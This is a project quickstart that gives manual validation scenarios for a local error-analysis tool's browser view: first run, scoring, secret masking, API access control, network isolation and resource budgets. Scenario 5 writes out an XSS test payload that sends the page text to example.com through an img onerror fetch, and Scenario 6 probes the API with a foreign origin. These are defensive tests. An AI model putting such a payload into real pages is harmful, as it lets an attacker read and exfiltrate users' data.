# Quickstart: Validating the Analysis View

**Date**: 2026-09-08 | **Plan**: [plan.md](./plan.md) | **Contract**: [contracts/ui-api.md](./contracts/ui-api.md)

How to run the Week 3 deliverable and prove it works. Each scenario maps to a success criterion in
[spec.md](./spec.md); together they are the Week 3 exit check.

Week 3 is the project's checkpoint, so the last section is not a scenario. It is a judgement, and it
is the one that decides whether Week 4 begins.

## Prerequisites

- Everything from Week 2's quickstart
- A project with real Git history, an uncommitted edit, and a real captured error
- A browser

```bash
BST=dist/backstory-win-x64/backstory.exe
$BST serve
# → http://127.0.0.1:7717/
```

## The demo (SC-002, SC-003, SC-004)

The moment Build Spec Section 3.3 calls the product demo, and the reason this week exists.

1. Edit the failing line in your project. Do not commit.
2. Open the printed URL.
3. Paste the stack trace into the paste area. Do not press anything.

**Expect**: the analysis replaces the input area without a click. The file you just edited is the
top suspect, expanded, with its signals shown as labelled chips. Beneath it, your own source with
the failing line marked. Beneath that, a plain statement that the line is not committed, and the
uncommitted diff, more prominent than the commit list beside it.

**Fails if** you had to press anything after pasting, or the diff is not the thing your eye lands on.

## Scenario 1 — First run (SC-001)

Move or rename the case store first, so the app has no remembered project:

```bash
mv "$APPDATA/backstory" "$APPDATA/backstory.bak"
$BST serve
```

**Expect**: one screen asking for a project folder, a chooser that lists directories, and after a
choice a single line naming the detected language, build system and whether it is a Git working
tree — then a focused paste area. **Time it from launch.** The budget is 45 seconds, with no account
and no file edited by hand.

Restore afterwards: `mv "$APPDATA/backstory.bak" "$APPDATA/backstory"`.

## Scenario 2 — Signals account for the score (SC-005)

Read any suspect on screen, then compare with the same case from the CLI:

```bash
$BST analyze --input crash.txt --project . --json | python -c "import sys,json; d=json.load(sys.stdin); [print(s['rank'], s['score'], sum(g['weight'] for g in s['signals'])) for s in d['suspects']]"
```

**Expect**: the chips on screen are the signals in the document, and each score equals the sum of
its signals. A screen that shows a rank without the reasons is the failure this whole design guards
against.

## Scenario 3 — An unsupported language (SC-006)

Paste a Python traceback, or a Node stack, from a file that exists in the project.

**Expect**: the `path:line` reference resolves and the source renders. Fewer signals, no symbol
demangling, and still a useful screen.

## Scenario 4 — Secrets on screen (SC-007)

Paste text containing a connection string, a bearer token and an `AWS_SECRET_ACCESS_KEY=…`.

**Expect**: each rendered as a visible masked chip naming the kind of value withheld, never a gap.
The redaction count is stated. The count is stated even when it is zero.

## Scenario 5 — Captured text is not markup (SC-008)

The security scenario, and the one most worth doing by hand.

```bash
cat > /tmp/hostile.txt <<'EOF'
System.Exception: <img src=x onerror="fetch('http://example.com/'+document.body.innerText)">
   at App.Thing.Go() in /path/to/Thing.cs:line 4
<script>alert('escaped')</script>
EOF
```

Paste it. Then open the browser's developer console.

**Expect**: the angle brackets appear on screen as characters. No image element, no script, no
network entry, and no console error about a blocked resource — because nothing tried. Check the
Network tab: it must be empty of anything but this origin.

**A single request to `example.com` here is a security defect, not a rendering one.**

## Scenario 6 — Nothing else can drive the interface (SC-009)

With the app running, from a terminal:

```bash
curl -i http://127.0.0.1:7717/api/projects
curl -i -H "Origin: http://evil.example" http://127.0.0.1:7717/api/projects
curl -i -H "X-Backstory-Session: wrong" http://127.0.0.1:7717/api/projects
```

**Expect**: `403` for all three. The first has no token, the second a foreign origin, the third a
wrong token. Then confirm the interface itself still works in the browser — the guard must refuse
strangers without refusing the developer.

Also confirm the port is not reachable from another machine on your network.

## Scenario 7 — Checking what was parsed (SC-014, SC-015)

Paste a trace mixing your code, framework frames and a file that does not exist.

**Expect**: your frames visible without interaction; framework frames behind a disclosure; the
unresolvable frame stating why; and the raw pasted text available, collapsed, matching what you
pasted. Every absence carries a reason where the content would have been.

## Scenario 8 — Degrading (SC-015)

Point the app at a folder that is not a Git repository and paste the same trace.

**Expect**: a complete analysis, and a plain statement that Git evidence is unavailable because the
project is not a work tree. Not a crash, not an empty section.

## Scenario 9 — Recent cases

Analyse two different errors, then press Escape.

**Expect**: both listed beneath the paste area with their error type, when they happened and whether
they were solved. Selecting one shows its analysis. A project with no cases shows no list at all —
not an empty-state card.

## Scenario 10 — No network, whole session (SC-010)

Start a packet capture on the loopback and on your real interface. Run a full session: first run,
paste, analyse, copy brief, reopen a case, close.

**Expect**: traffic on loopback only. Nothing to any external address, no DNS lookup, no
certificate check, no update ping.

## Scenario 11 — Budgets (SC-011, SC-012, SC-016)

```bash
# cold start, from launch to a usable paste area
# idle working set after 60 seconds with the tab open
# then close the tab and wait for the grace period
tasklist | grep -i backstory
```

**Expect**: interactive under 2 seconds; idle under 200 MB; and **no backstory process running**
after the tab is closed and the grace period elapses. The last of those is Principle IV, and it is
the one most likely to be quietly broken by a later change.

## Week 3 exit check

Scenarios **the demo, 2, 4, 5, 6 and 11** must all pass. Scenario 5 and Scenario 6 are the
non-negotiable pair: one is the promise that captured text cannot act, the other that nothing but
the developer can drive a program that reads their source.

### And then the judgement

Build Spec Section 13 makes this week a gate rather than a milestone:

> **Is the analysis view genuinely useful before any agent is connected?**

No scenario above can answer that. It is answered by using it on your own real failures for a
working day and noticing whether you open it when no agent will be involved at all.

- **Passing** means the screen earns its place on its own. Week 4 begins.
- **Failing** means the analysis is what to fix — not the screen, and not by adding an agent. The
  Build Spec is explicit that this is the moment to stop, and the whole reason the checkpoint sits
  here rather than after Week 4 is that an agent makes a weak analysis harder to see, not better.

Record the answer here, with the date and what it was based on.
